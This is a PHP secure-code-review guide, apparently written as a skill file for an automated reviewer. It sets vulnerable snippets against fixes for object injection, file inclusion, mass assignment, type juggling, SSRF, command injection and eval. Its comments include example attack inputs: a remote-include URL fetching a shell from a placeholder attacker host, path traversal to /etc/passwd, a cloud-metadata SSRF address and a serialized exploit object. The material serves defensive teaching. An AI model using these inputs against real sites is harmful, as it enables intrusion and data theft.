---
name: php-security-review
description: >
  Review PHP source code for security vulnerabilities including unserialize object injection,
  include/require file inclusion with user input, extract/parse_str mass assignment, preg_replace
  /e modifier code execution, type juggling (== vs ===), file_get_contents SSRF,
  shell_exec/system/passthru command injection, and eval injection.
  Use when reviewing PHP source code for security vulnerabilities.
---

# PHP Security Review

## Purpose

Systematically identify security vulnerabilities in PHP codebases by examining deserialization
patterns, file inclusion, variable manipulation, regex execution, type comparison, server-side
request forgery, command execution, and code evaluation. Covers core PHP and common frameworks
including Laravel, Symfony, WordPress, and Drupal.

## Prerequisites

- Access to the target PHP source code and `composer.json` / `composer.lock`
- Familiarity with PHP built-in functions and their security implications
- Understanding of PHP's type system and coercion rules
- Knowledge of the PHP version in use (5.x vs 7.x vs 8.x have different defaults)
- Awareness of `php.ini` settings that affect security (register_globals, allow_url_include)

## Core Workflow

### Phase 1: Inventory and Attack Surface Mapping

1. Identify all entry points: route handlers, direct PHP scripts, API endpoints, cron jobs
2. Map superglobal usage: `$_GET`, `$_POST`, `$_REQUEST`, `$_COOKIE`, `$_SERVER`, `$_FILES`
3. Review `php.ini` or `.htaccess` for dangerous directives (`allow_url_include`, `display_errors`)
4. Catalog `composer.json` dependencies for known CVEs
5. Check for `.env` file accessibility from web root
6. Note PHP version — many dangerous functions removed or deprecated in 8.x
7. Search for direct file access patterns (scripts outside routed framework)

### Phase 2: Object Injection via unserialize

**Vulnerable: unserialize with user-controlled data**
```php
// VULNERABLE — unserialize of user input
$data = unserialize($_COOKIE['user_data']); // Object injection

// VULNERABLE — unserialize from database with tainted data
$row = $db->query("SELECT settings FROM users WHERE id = $id");
$settings = unserialize($row['settings']); // if attacker controls settings column

// Attacker crafts serialized payload exploiting __wakeup(), __destruct(), __toString()
// O:8:"Exploit":1:{s:4:"file";s:11:"/etc/passwd";}
```

**Secure alternatives:**
```php
// SECURE — use json_encode / json_decode
$data = json_decode($_COOKIE['user_data'], true);

// SECURE — if unserialize is required, restrict allowed classes (PHP 7.0+)
$data = unserialize($input, ['allowed_classes' => ['SafeClass']]);

// SECURE — use HMAC to verify serialized data integrity
$expected = hash_hmac('sha256', $serialized, $secret_key);
if (hash_equals($expected, $signature)) {
    $data = unserialize($serialized, ['allowed_classes' => false]);
}
```

### Phase 3: File Inclusion Vulnerabilities

**Vulnerable: include/require with user input**
```php
// VULNERABLE — Local File Inclusion (LFI)
$page = $_GET['page'];
include("templates/" . $page . ".php");
// Attacker: ?page=../../etc/passwd%00   (null byte in PHP < 5.3.4)
// Attacker: ?page=php://filter/convert.base64-encode/resource=config

// VULNERABLE — Remote File Inclusion (RFI) if allow_url_include=On
include($_GET['module']); // Attacker: ?module=http://evil.com/shell.php

// VULNERABLE — dynamic require
$class = $_POST['handler'];
require_once("handlers/$class.php");
```

**Secure alternatives:**
```php
// SECURE — allowlist of valid pages
$allowed = ['home', 'about', 'contact'];
$page = $_GET['page'];
if (in_array($page, $allowed, true)) {
    include("templates/{$page}.php");
}

// SECURE — use realpath to prevent traversal
$base = realpath(__DIR__ . '/templates');
$path = realpath(__DIR__ . '/templates/' . $page . '.php');
if ($path && strpos($path, $base) === 0) {
    include($path);
}

// SECURE — use autoloading with namespaces (no user-controlled paths)
```

### Phase 4: Mass Assignment via extract and parse_str

**Vulnerable: extract overwrites variables**
```php
// VULNERABLE — extract overwrites existing variables
$isAdmin = false;
extract($_GET); // Attacker: ?isAdmin=1 — now $isAdmin === "1" (truthy)

// VULNERABLE — parse_str without second parameter (PHP < 8.0)
parse_str($_SERVER['QUERY_STRING']); // creates variables from query string
// Attacker: ?isAdmin=1&secretToken=attacker_value

// VULNERABLE — variable variables
$key = $_GET['key'];
$$key = $_GET['value']; // arbitrary variable overwrite
```

**Secure alternatives:**
```php
// SECURE — extract with EXTR_SKIP or EXTR_PREFIX_ALL
extract($_GET, EXTR_PREFIX_ALL, 'get'); // creates $get_param instead of $param

// SECURE — parse_str with array output
parse_str($_SERVER['QUERY_STRING'], $params); // populates array, not scope
$value = $params['key'] ?? null;

// SECURE — explicit variable assignment
$name = $_GET['name'] ?? '';
$email = $_GET['email'] ?? '';
```

### Phase 5: Regex Code Execution and Type Juggling

**preg_replace /e modifier (removed in PHP 7.0):**
```php
// VULNERABLE — /e modifier evaluates replacement as PHP code
$html = preg_replace('/(.*)/e', 'strtoupper("\\1")', $userInput);
// Attacker crafts input to execute arbitrary PHP via replacement

// In PHP 7+, use preg_replace_callback instead
```

**Type juggling vulnerabilities:**
```php
// VULNERABLE — loose comparison allows bypass
if ($_GET['token'] == $secret_token) {  // loose ==
    grant_access();
}
// Attacker: if $secret_token starts with "0e", ?token=0 matches
// "0e123" == 0 evaluates to true (scientific notation → 0)
// "0e123" == "0" also true in older PHP

// VULNERABLE — switch uses loose comparison
switch ($_GET['action']) {
    case 0: admin_action(); break; // "anything" == 0 is true
}

// VULNERABLE — in_array loose comparison
if (in_array($_GET['id'], [1, 2, 3])) { // "1abc" matches 1
    process($id);
}
```

**Secure alternatives:**
```php
// SECURE — strict comparison
if ($_GET['token'] === $secret_token) {
    grant_access();
}

// SECURE — hash_equals for timing-safe comparison
if (hash_equals($secret_token, $_GET['token'])) {
    grant_access();
}

// SECURE — in_array with strict flag
if (in_array($_GET['id'], [1, 2, 3], true)) {
    process($id);
}
```

### Phase 6: SSRF via file_get_contents and Command Injection

**SSRF patterns:**
```php
// VULNERABLE — file_get_contents with user URL
$url = $_GET['url'];
$content = file_get_contents($url); // SSRF to internal services
// Attacker: ?url=http://169.254.169.254/latest/meta-data/

// VULNERABLE — curl with user-controlled URL
$ch = curl_init($_POST['webhook_url']);
curl_exec($ch); // SSRF

// VULNERABLE — fopen with URL wrappers
$fp = fopen($_GET['file'], 'r'); // file://, php://, http:// all work
```

**Command injection:**
```php
// VULNERABLE — shell_exec, system, passthru, exec
$output = shell_exec("ping -c 1 " . $_GET['host']); // command injection
system("convert " . $_FILES['img']['tmp_name'] . " output.png");
$result = `ls {$_GET['dir']}`; // backtick operator

// VULNERABLE — popen
$handle = popen("grep " . $_GET['term'] . " /var/log/app.log", "r");
```

**Secure alternatives:**
```php
// SECURE — SSRF: validate URL scheme and host
$url = filter_var($_GET['url'], FILTER_VALIDATE_URL);
$parsed = parse_url($url);
$allowed_hosts = ['api.example.com', 'cdn.example.com'];
if (!in_array($parsed['host'], $allowed_hosts, true)) {
    die('Invalid URL');
}

// SECURE — command injection: escapeshellarg / escapeshellcmd
$host = escapeshellarg($_GET['host']);
$output = shell_exec("ping -c 1 $host");

// SECURE — use PHP functions instead of shell commands
$ip = filter_var($_GET['host'], FILTER_VALIDATE_IP);
if ($ip) {
    // Use socket functions instead of ping
}
```

### Phase 7: Eval and Dynamic Code Execution

**Vulnerable patterns:**
```php
// VULNERABLE — eval with user input
eval($_POST['code']); // direct RCE

// VULNERABLE — assert in PHP 5/7.x (evaluates string as code)
assert($_GET['check']); // RCE in PHP < 8.0

// VULNERABLE — create_function (removed in PHP 8.0)
$func = create_function('$a', $_GET['body']); // code injection

// VULNERABLE — preg_replace with /e (PHP < 7.0)
preg_replace('/.*/e', $_GET['replacement'], '');

// VULNERABLE — usort with user callback
usort($array, $_GET['callback']); // attacker: callback=system
```

**Secure alternatives:**
```php
// SECURE — never eval user input; use data-driven logic
$allowed_ops = ['sum' => fn($a) => array_sum($a), 'count' => fn($a) => count($a)];
$op = $allowed_ops[$_GET['operation']] ?? null;
if ($op) {
    $result = $op($data);
}

// SECURE — use Closure or explicit callable validation
$allowed_callbacks = ['array_sum', 'count', 'array_unique'];
if (in_array($_GET['callback'], $allowed_callbacks, true)) {
    usort($array, $_GET['callback']);
}
```

## Quick Reference

| Vulnerability Class     | Dangerous Pattern                        | Secure Alternative                        |
|------------------------|------------------------------------------|-------------------------------------------|
| Object Injection       | `unserialize($user_input)`               | `json_decode()`, class allowlist          |
| File Inclusion         | `include($user_input)`                   | Allowlist, `realpath()` validation        |
| Mass Assignment        | `extract($_GET)`, `parse_str()`          | Explicit assignment, `EXTR_PREFIX_ALL`    |
| Regex Code Exec        | `preg_replace('/e', ...)`                | `preg_replace_callback()`                 |
| Type Juggling          | `==` loose comparison                    | `===` strict, `hash_equals()`            |
| SSRF                   | `file_get_contents($user_url)`           | URL allowlist, scheme validation          |
| Command Injection      | `shell_exec($user_input)`                | `escapeshellarg()`, PHP native functions  |
| Code Execution         | `eval()`, `assert()`, `create_function()`| Data-driven logic, callable allowlist     |

## Constraints

- This skill covers static source code analysis only — not runtime or dynamic testing
- PHP version matters significantly: many dangerous functions removed in 7.0 and 8.0
- Type juggling bugs require understanding PHP's coercion table — test specific value pairs
- `escapeshellarg()` is platform-dependent (Windows vs Linux) — verify target OS
- WordPress/Drupal plugins may use legacy patterns not found in modern frameworks
- `php.ini` settings (allow_url_include, open_basedir) can mitigate some issues at runtime
- Composer dependency audit should complement source code review (`composer audit`)
